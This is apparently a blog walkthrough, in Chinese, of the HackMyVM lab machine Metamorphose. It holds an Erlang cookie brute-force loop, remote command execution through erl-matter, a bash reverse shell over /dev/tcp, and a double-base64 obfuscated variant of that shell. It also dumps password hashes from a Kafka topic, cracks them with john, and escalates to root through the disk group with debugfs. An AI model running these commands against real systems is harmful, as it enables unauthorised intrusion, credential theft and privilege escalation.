---
date: 2024-12-16T22:25:01+08:00
title : 'HackMyVM-Metamorphose'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sT -sVC -O 192.168.1.29 -p 22,4369,41299 -o nmapscan/nmap_tcp
PORT      STATE  SERVICE VERSION
22/tcp    open   ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 a6:af:c3:72:91:52:e9:4d:e5:c7:7e:99:bd:15:97:fd (ECDSA)
|_  256 d8:77:85:74:f5:95:3d:0e:04:78:7d:f2:47:01:f9:98 (ED25519)
4369/tcp  open   epmd    Erlang Port Mapper Daemon
| epmd-info:
|   epmd_port: 4369
|   nodes:
|_    network: 33015
41299/tcp closed unknown
MAC Address: 08:00:27:20:5B:AB (Oracle VirtualBox virtual NIC)
```

Erlang Port Mapper Daemon (epmd) 作为分布式 Erlang 实例的协调者。它负责将符号节点名称映射到机器地址，基本上确保每个节点名称与特定地址相关联。epmd 的这一角色对于不同 Erlang 节点在网络中的无缝交互和通信至关重要。

```text
$ nmap -sV -Pn -n -T4 -p 4369 --script epmd-info 192.168.1.29
PORT     STATE SERVICE VERSION
4369/tcp open  epmd    Erlang Port Mapper Daemon
| epmd-info:
|   epmd_port: 4369
|   nodes:
|_    network: 34735
MAC Address: 08:00:27:20:5B:AB (Oracle VirtualBox virtual NIC)
```

用 Erlang 编写的程序内置了对分布式计算（集群）的支持。集群节点使用 Erlang/OTP 分发协议进行通信，该协议提供了执行 OS 命令请求的可能性。

要连接，您需要知道秘密短语 — Erlang 术语中的“cookie”。此短语存储在文件中或程序的目录中。对于 CouchDB，这是 file.erlang.cookievm.args/opt/couchdb/etc/vm.args

```text
$ git clone https://github.com/gteissier/erl-matter.git
```

这个脚本比较好用Z

```text
$ echo 'for cookie in $(cat /usr/share/wordlists/rockyou.txt ); do echo $cookie; python2 erl-matter/shell-erldp.py 192.168.1.29 34735 "$cookie"; done' > 1.sh; bash 1.sh
...
wrong cookie, auth unsuccessful
batman
[*] authenticated onto victim

$ python2 erl-matter/shell-erldp.py 192.168.1.29 34735 "batman" 'bash -c "bash -i >& /dev/tcp/192.168.1.30/1234 0>&1"'
[*] authenticated onto victim

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.30] from (UNKNOWN) [192.168.1.29] 35062
bash: cannot set terminal process group (1531): Inappropriate ioctl for device
bash: no job control in this shell
melbourne@metamorphose:/$ id
uid=1000(melbourne) gid=1000(melbourne) groups=1000(melbourne),100(users)
```

另外:

双 base64 法

```text
# bash -i &>/dev/tcp/172.20.10.8/1234 <&1
# YmFzaCAtaSAmPi9kZXYvdGNwLzE3Mi4yMC4xMC44LzEyMzQgPCYx
# WW1GemFDQXRhU0FtUGk5a1pYWXZkR053THpFM01pNHlNQzR4TUM0NEx6RXlNelFnUENZeA==
# echo${IFS}WW1GemFDQXRhU0FtUGk5a1pYWXZkR053THpFM01pNHlNQzR4TUM0NEx6RXlNelFnUENZeA==|ba''se''6''4${IFS}-''d|ba''se''64${IFS}-''d|b''a''s''h

$ python2 shell-erldp.py 172.20.10.3 40121 batman
[*] authenticated onto victim
172.20.10.3:40121 $ echo${IFS}WW1GemFDQXRhU0FtUGk5a1pYWXZkR053THpFM01pNHlNQzR4TUM0NEx6RXlNelFnUENZeA==|ba''se''6''4${IFS}-''d|ba''se''64${IFS}-''d|b''a''s''h


╔══════════╣ Active Ports
╚ https://book.hacktricks.xyz/linux-hardening/privilege-escalation#open-ports
tcp   LISTEN 0      128               0.0.0.0:22         0.0.0.0:*
tcp   LISTEN 0      128               0.0.0.0:34735      0.0.0.0:*    users:(("beam.smp",pid=1321,fd=17))
tcp   LISTEN 0      128                  [::]:22            [::]:*
tcp   LISTEN 0      50                      *:34931            *:*
tcp   LISTEN 0      50                      *:2181             *:*
tcp   LISTEN 0      50                      *:37163            *:*
tcp   LISTEN 0      4096                    *:4369             *:*
tcp   LISTEN 0      50     [::ffff:127.0.0.1]:9092             *:*

melbourne@metamorphose:/$ ps -ef
```

我们看到有个叫做 kafka 的进程

Kafka 是一个分布式流媒体平台

kafka官网：http://kafka.apache.org/

Kafka作为一个集群运行在一个或多个可跨多个数据中心的服务器上。

Kafka集群以称为 topics主题 的类别存储记录流。

每条记录都包含一个键，一个值和一个时间戳。

Producer API（生产者API）允许应用程序发布记录流至一个或多个kafka的topics（主题）。

Consumer API（消费者API）允许应用程序订阅一个或多个topics（主题），并处理所产生的对他们记录

的数据流。

Streams API（流API）允许应用程序充当流处理器，从一个或多个topics（主题）消耗的输入流，并产生

一个输出流至一个或多个输出的topics（主题），有效地变换所述输入流，以输出流。

Connector API（连接器API）允许构建和运行kafka topics（主题）连接到现有的应用程序或数据系统

中重用生产者或消费者。例如，关系数据库的连接器可能捕获对表的每个更改。

```text
melbourne@metamorphose:/opt/kafka$ ./bin/kafka-topics.sh --list --bootstrap-server 127.0.0.1:9092
__consumer_offsets
internal_logs
user_feedback
users.properties

melbourne@metamorphose:/opt/kafka$ ./bin/kafka-console-consumer.sh --bootstrap-server 127.0.0.1:9092 --topic users.properties --from-beginning
{"username": "root", "password": "e2f7a3617512ed81aa68c7be9c435609cfb513b021ce07ee9d2759f08f4d9054", "email": "root@metamorphose.hmv", "role": "admin"}
{"username": "saman", "password": "5b5ba511537a7871212f7a978f708aef60a02b80e77ed14dcc59cbd019d6791d", "email": "saman@metamorphose.hmv", "role": "editor"}
...
{"username": "aviva", "password": "9daa3d43959547cb632bd9234454ac4a655b1b56d2bcee35d72e9121c0e82768", "email": "aviva@metamorphose.hmv", "role": "user"}
{"username": "chabane", "password": "966c4d1242e3c0003d6941ef1a202998ec3b48370728e40505096bfb54039e55", "email": "chabane@metamorphose.hmv", "role": "admin"}

melbourne@metamorphose:/opt/kafka$ grep -E '/bin/(sh|bash|zsh|fish|dash)' /etc/passwd
root:x:0:0:root:/root:/bin/bash
melbourne:x:1000:1000:,,,:/home/melbourne:/bin/bash
coralie:x:1001:1001::/home/coralie:/bin/bash

$ grep -E "(melbourne|coralie)" kafka_cred
{"username": "melbourne", "password": "a08aa555a5e5b7a73125cf367176ce446eb1d0c07a068077ab4f740a8fded545", "email": "melbourne@metamorphose.hmv", "role": "admin"}
{"username": "coralie", "password": "9bf4bc753cfb7e1abafb74ec6e3e22e7d47622d2f39a2652b405d34fd50f023e", "email": "coralie@metamorphose.hmv", "role": "admin"}

$ hash-identifier
 HASH: 9bf4bc753cfb7e1abafb74ec6e3e22e7d47622d2f39a2652b405d34fd50f023e

Possible Hashs:
[+] SHA-256
[+] Haval-256

$ john --wordlist=/usr/share/wordlists/rockyou.txt hash --format=Raw-SHA256
my2monkeys       (?)

$ ssh coralie@192.168.1.29
coralie@metamorphose:~$ id
uid=1001(coralie) gid=1001(coralie) groups=1001(coralie),6(disk)

coralie@metamorphose:~$ cat user.txt
aab176494645050f3e8a7b081d443d3b
```

我们是 disk 组的，有一个提权方案

由于靶机上没有debugfs 我们从自己的机器上传输一个

```text
coralie@metamorphose:~$ wget http://192.168.1.30/debugfs

coralie@metamorphose:~$ ldd debugfs
./debugfs: /lib/x86_64-linux-gnu/libc.so.6: version `GLIBC_2.38' not found (required by ./debugfs)
        linux-vdso.so.1 (0x00007fffb92ae000)
        libext2fs.so.2 => /lib/x86_64-linux-gnu/libext2fs.so.2 (0x00007fc07c6e4000)
        libe2p.so.2 => /lib/x86_64-linux-gnu/libe2p.so.2 (0x00007fc07c6d9000)
        libss.so.2 => /lib/x86_64-linux-gnu/libss.so.2 (0x00007fc07c6d0000)
        libcom_err.so.2 => /lib/x86_64-linux-gnu/libcom_err.so.2 (0x00007fc07c6ca000)
        libblkid.so.1 => /lib/x86_64-linux-gnu/libblkid.so.1 (0x00007fc07c673000)
        libuuid.so.1 => /lib/x86_64-linux-gnu/libuuid.so.1 (0x00007fc07c667000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fc07c486000)
        /lib64/ld-linux-x86-64.so.2 (0x00007fc07c79d000)

coralie@metamorphose:~$ ./debugfs
./debugfs: /lib/x86_64-linux-gnu/libc.so.6: version `GLIBC_2.38' not found (required by ./debugfs)

coralie@metamorphose:~$ mkdir debugfs-to-vuln; cd debugfs-to-vuln; cp /lib64/ld-linux-x86-64.so.2 .; cp /usr/sbin/debugfs .; cp /lib/x86_64-linux-gnu/libc.so.6 .
coralie@metamorphose:~$ patchelf ./debugfs --set-interpreter ./ld-linux-x86-64.so.2;
patchelf ./debugfs --replace-needed  libc.so.6  ./libc.so.6
nn/article/details/141106345

$ zip -r debugfs-to-vuln.zip debugfs-to-vuln

coralie@metamorphose:~/debugfs-to-vuln$ df -h
Filesystem      Size  Used Avail Use% Mounted on
udev            962M     0  962M   0% /dev
tmpfs           197M  552K  197M   1% /run
/dev/sda1        29G  4.4G   23G  17% /
tmpfs           984M     0  984M   0% /dev/shm
tmpfs           5.0M     0  5.0M   0% /run/lock
tmpfs           197M     0  197M   0% /run/user/1001

coralie@metamorphose:~/debugfs-to-vuln$ ./debugfs /dev/sda1
debugfs 1.47.2 (1-Jan-2025)
debugfs:  ls
debugfs:  cd /root
debugfs:  ls
debugfs:  cat root.txt
ac7f9ad56c6a07f55cdfd71aec2e04d5
```
